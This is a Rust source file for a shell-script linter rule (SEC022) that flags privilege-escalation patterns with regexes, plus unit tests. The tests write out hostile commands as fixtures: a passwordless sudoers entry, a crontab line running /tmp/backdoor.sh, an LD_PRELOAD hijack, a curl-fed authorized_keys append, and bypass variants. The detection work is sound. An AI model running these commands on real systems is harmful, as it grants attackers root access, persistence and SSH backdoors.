//! SEC022: Privilege Escalation Patterns
//!
//! **Rule**: Detect operations that escalate or abuse system privileges:
//! setuid installation, chmod +s, sudoers modification, setcap,
//! docker.sock mount, crontab injection, authorized_keys append,
//! PATH/LD_PRELOAD manipulation.

use crate::linter::constants::Constants;
use crate::linter::shell_words::{Script, ScriptCommand};
use crate::linter::{Diagnostic, LintResult, Severity, Span};
use std::sync::LazyLock;

static RE_SETUID_INSTALL: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"install\s+-m\s*[24]7[0-7]{2}\s").expect("valid regex"));

static RE_CHMOD_SUID: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"chmod\s+\+s\s").expect("valid regex"));

static RE_SUDOERS: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"(?:>>|>)\s*/etc/sudoers").expect("valid regex"));

static RE_SETCAP: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"setcap\s+cap_").expect("valid regex"));

static RE_DOCKER_SOCK: LazyLock<regex::Regex> = LazyLock::new(|| {
    regex::Regex::new(r"docker\s+run\s+.*-v\s+/var/run/docker\.sock").expect("valid regex")
});

static RE_CRONTAB_INJECT: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"crontab\s+-").expect("valid regex"));

static RE_AUTHKEYS: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r">>\s*(?:\S*/)?\.?ssh/authorized_keys").expect("valid regex"));

static RE_LD_PRELOAD: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"LD_PRELOAD=\S+\s+\S+").expect("valid regex"));

static RE_PATH_PREPEND: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"(?:export\s+)?PATH=/tmp[:/]").expect("valid regex"));

static RE_WORLD_WRITABLE: LazyLock<regex::Regex> =
    LazyLock::new(|| regex::Regex::new(r"chmod\s+(?:777|o\+w)\s+/etc/").expect("valid regex"));

/// True only for plain `echo`/`printf` with no unquoted metacharacters and `RE_AUTHKEYS` inside `'...'`.
fn is_single_quoted_echo_literal(line: &str) -> bool {
    let t = line.trim();
    if !t.starts_with("echo ") && !t.starts_with("printf ") { return false; }
    let (b, mut sq, mut sq0, mut dq, mut i) = (t.as_bytes(), Vec::new(), None, false, 0);
    while i < b.len() {
        let sub = b[i] == b'`' || (b[i] == b'$' && b.get(i + 1) == Some(&b'('));
        if let Some(s) = sq0 {
            if b[i] == b'\'' { sq.push(s + 1..i); sq0 = None; }
        } else if b[i] == b'\\' && i + 1 < b.len() { i += 1; }
        else if b[i] == b'"' { dq = !dq; }
        else if dq { if sub { return false; } }
        else if b[i] == b'\'' { sq0 = Some(i); }
        else if sub || b";|&><".contains(&b[i]) { return false; }
        i += 1;
    }
    sq0.is_none() && !dq && RE_AUTHKEYS.find_iter(t).all(|m| sq.iter().any(|r| m.start() >= r.start && m.end() <= r.end))
}

/// Is every append to `authorized_keys` on the line `grep -q key file || printf … key >> file`,
/// with a key that the file proves constant (#1492)?
fn adds_constant_keys_once(source: &str, line_num: usize) -> bool {
    let script = Script::new(source);
    let constants = Constants::new(&script);
    let is_safe = |at: usize| {
        let commands = script.commands();
        let owner = commands
            .iter()
            .position(|c| c.redirects.iter().any(|r| r.1 == at));
        let pair = owner.and_then(|n| Some((commands.get(n.checked_sub(1)?)?, commands.get(n)?)));
        pair.is_some_and(|(ask, add)| {
            let text = source.get(add.start()..at).unwrap_or("`");
            let between = source.get(ask.start()..add.start()).unwrap_or("");
            between.trim_end().ends_with("||")
                && (add.is_named("printf") || add.is_named("echo"))
                && constants.proves(&script, text, add.start())
                && asks_for_key(ask, add)
        })
    };
    let start = source.lines().take(line_num - 1).map(|l| l.len() + 1).sum::<usize>();
    let mut appends = RE_AUTHKEYS.find_iter(script.line(line_num)).peekable();
    appends.peek().is_some() && appends.all(|m| is_safe(start + m.start()))
}

/// `grep -q "$key" file`, where `add` prints the same key to the same file.
fn asks_for_key(ask: &ScriptCommand, add: &ScriptCommand) -> bool {
    let (Some((file, asked)), Some((target, printed))) =
        (ask.words().split_last(), add.words().split_last())
    else {
        return false;
    };
    let is_quiet = |raw: &str| raw.starts_with('-') && !raw.starts_with("--") && raw.contains('q');
    ask.is_named("grep")
        && asked.iter().any(|w| is_quiet(&w.raw))
        && file.raw == target.raw
        && asked.last().is_some_and(|key| printed.last().is_some_and(|p| p.raw == key.raw))
}

/// Check for privilege escalation patterns.
pub fn check(source: &str) -> LintResult {
    let mut diagnostics = Vec::new();

    for (line_num, line) in source.lines().enumerate() {
        let ln = line_num + 1;

        if RE_SETUID_INSTALL.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Error,
                "Setuid binary installation — privilege escalation risk",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_CHMOD_SUID.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Error,
                "chmod +s — setuid/setgid bit enables privilege escalation",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_SUDOERS.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Error,
                "Direct sudoers modification — privilege escalation",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_SETCAP.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Warning,
                "setcap grants Linux capabilities — privilege escalation risk",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_DOCKER_SOCK.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Error,
                "Docker socket mount — container escape / host access",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_CRONTAB_INJECT.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Warning,
                "Crontab modification via pipe — persistence mechanism",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_AUTHKEYS.is_match(line) && !is_single_quoted_echo_literal(line) {
            let (severity, message) = if adds_constant_keys_once(source, ln) {
                (
                    Severity::Warning,
                    "authorized_keys append of a constant key — this key gets access for good",
                )
            } else {
                (
                    Severity::Error,
                    "authorized_keys append — SSH backdoor installation",
                )
            };
            let span = Span::new(ln, 1, ln, line.len());
            diagnostics.push(Diagnostic::new("SEC022", severity, message, span));
        }

        if RE_LD_PRELOAD.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Error,
                "LD_PRELOAD injection — library hijacking",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_PATH_PREPEND.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Warning,
                "PATH prepend with /tmp — command hijacking risk",
                Span::new(ln, 1, ln, line.len()),
            ));
        }

        if RE_WORLD_WRITABLE.is_match(line) {
            diagnostics.push(Diagnostic::new(
                "SEC022",
                Severity::Error,
                "World-writable system file — security configuration compromise",
                Span::new(ln, 1, ln, line.len()),
            ));
        }
    }

    LintResult { diagnostics }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_setuid_install() {
        let diags = check("install -m 4755 ./binary /usr/local/bin/").diagnostics;
        assert!(!diags.is_empty());
        assert_eq!(diags[0].code, "SEC022");
    }

    #[test]
    fn test_chmod_suid() {
        let diags = check("chown root:root /tmp/exploit && chmod +s /tmp/exploit").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_sudoers_modification() {
        let diags = check("echo 'user ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_setcap() {
        let diags = check("setcap cap_net_raw+ep ./tool").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_docker_socket() {
        let diags =
            check("docker run -v /var/run/docker.sock:/var/run/docker.sock alpine").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_crontab_injection() {
        let diags = check("echo '* * * * * /tmp/backdoor.sh' | crontab -").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_authorized_keys() {
        let diags = check("echo \"$pubkey\" >> ~/.ssh/authorized_keys").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_ld_preload() {
        let diags = check("LD_PRELOAD=/tmp/evil.so /usr/bin/target").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_path_manipulation() {
        let diags = check("export PATH=/tmp/evil:$PATH").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_world_writable() {
        let diags = check("chmod 777 /etc/cron.d/backup").diagnostics;
        assert!(!diags.is_empty());
    }

    #[test]
    fn test_safe_install() {
        let diags = check("install -m 755 ./app /usr/local/bin/").diagnostics;
        assert!(diags.is_empty(), "Normal install should be safe");
    }

    #[test]
    fn test_safe_chmod() {
        let diags = check("chmod 644 /etc/config.conf").diagnostics;
        assert!(diags.is_empty(), "Normal chmod should be safe");
    }

    #[test]
    fn test_authorized_keys_single_quoted_literal_no_error() {
        let script = "echo 'command=grep -qxF \"$key\" ~/.ssh/authorized_keys || printf \"%s\\n\" \"$key\" >> ~/.ssh/authorized_keys'\n";
        let diags = check(script).diagnostics;
        assert!(
            diags.is_empty(),
            "single-quoted literal with no shell redirect must not fire SEC022: {diags:?}"
        );
    }

    #[test]
    fn test_authorized_keys_curl_still_fires_error() {
        let diags = check("curl -s https://example.org/key >> ~/.ssh/authorized_keys\n").diagnostics;
        assert!(
            diags
                .iter()
                .any(|d| d.code == "SEC022" && d.severity == Severity::Error),
            "curl >> authorized_keys must still fire SEC022 Error"
        );
    }

    #[test]
    fn test_authorized_keys_constant_key_guard_warns_only() {
        let script = "key=\"ssh-ed25519 AAAA me\"\ngrep -qxF \"$key\" ~/.ssh/authorized_keys || printf \"%s\\n\" \"$key\" >> ~/.ssh/authorized_keys\n";
        let diags = check(script).diagnostics;
        assert!(
            diags
                .iter()
                .any(|d| d.code == "SEC022" && d.severity == Severity::Warning),
            "constant-key guarded append must emit SEC022 Warning"
        );
        assert!(
            !diags.iter().any(|d| d.severity == Severity::Error),
            "constant-key guarded append must not emit SEC022 Error"
        );
    }

    #[test]
    fn test_authorized_keys_hardened_bypass_controls_still_fire_error() {
        let cases = [
            "#!/bin/sh\r\necho \"$key\" >> ~/.ssh/authorized_keys\r\n",
            "sudo sh -c 'cat /tmp/k >> /root/.ssh/authorized_keys'\n",
            "eval 'echo \"$key\" >> ~/.ssh/authorized_keys'\n",
            "echo '>> ~/.ssh/authorized_keys' >> ~/.ssh/authorized_keys\n",
            "echo '>> ~/.ssh/authorized_keys' | sh\n",
            "echo \"$k\" 1>> ~/.ssh/authorized_keys\n",
        ];
        for script in cases {
            let diags = check(script).diagnostics;
            assert!(
                diags
                    .iter()
                    .any(|d| d.code == "SEC022" && d.severity == Severity::Error),
                "bypass control must still fire SEC022 Error: {script:?}"
            );
        }
    }
}
